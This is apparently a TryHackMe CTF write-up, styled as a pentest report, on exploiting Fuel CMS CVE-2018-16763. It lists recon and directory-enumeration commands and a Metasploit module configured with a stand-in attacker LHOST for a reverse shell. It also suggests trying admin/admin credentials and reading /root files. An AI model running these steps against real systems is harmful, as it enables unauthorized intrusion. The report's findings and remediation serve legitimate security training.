# Ignite — TryHackMe

**Category:** CMS Exploitation (Fuel CMS) | **Difficulty:** Easy | **Type:** CTF Challenge

---

## 1. Executive Summary

Ignite hosts a Fuel CMS instance running a version vulnerable to an unauthenticated RCE (CVE-2018-16763), reachable via a known Metasploit module. Default/weak credentials are also present for the CMS admin panel as a secondary path. Root is reached without a distinct local privesc step, as the exploited web service runs with elevated rights in this build.

**Overall risk: Critical** — unauthenticated pre-auth RCE against a public-facing CMS.

## 2. Scope & Methodology
- Web enumeration and CMS fingerprinting
- CVE research against identified CMS version
- Metasploit-based exploitation
- Credential-based access as a fallback path

## 3. Technical Walkthrough

### Recon
```bash
nmap -sC -sV -p- <TARGET_IP>
whatweb http://<TARGET_IP>
```
Confirms Apache + PHP, and the login/version banner identifies **Fuel CMS**.

### Enumeration
```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```
Reveals `/fuel/` admin login. Default credential pair `admin`/`admin` is worth testing first — CMS installs are frequently left at defaults.

### Exploitation — CVE-2018-16763
```bash
searchsploit fuel cms
```
Or via Metasploit:
```
msfconsole
use exploit/multi/http/fuelcms_rce
set RHOSTS <TARGET_IP>
set LHOST <ATTACKER_IP>
run
```
The vulnerability is an unauthenticated SQL injection leading to PHP code execution through Fuel CMS's data-input evaluation. Yields a shell as the web service user, which in this deployment has sufficient rights to read `/root` content directly (no further privesc chain in this build).

### Flag Retrieval
```bash
find / -iname "flag*" 2>/dev/null
cat /root/flag.txt
```

## 4. Findings

| # | Finding | Severity | CVSS 3.1 |
|---|---|---|---|
| F1 | Fuel CMS unauthenticated RCE (CVE-2018-16763) | Critical | 9.8 |
| F2 | Default administrative credentials in use | Critical | 9.8 |
| F3 | Web service process running with excessive filesystem privileges | High | 8.6 |

## 5. Remediation
1. Patch/upgrade Fuel CMS past the vulnerable version; monitor CVE feeds for CMS dependencies.
2. Force credential rotation on first login; disallow default admin/admin pairs.
3. Run web services under a dedicated, least-privilege service account — never with root-adjacent filesystem access.

## 6. Skills Demonstrated
CMS fingerprinting (`whatweb`), CVE-to-exploit mapping, Metasploit module configuration, default-credential testing discipline.
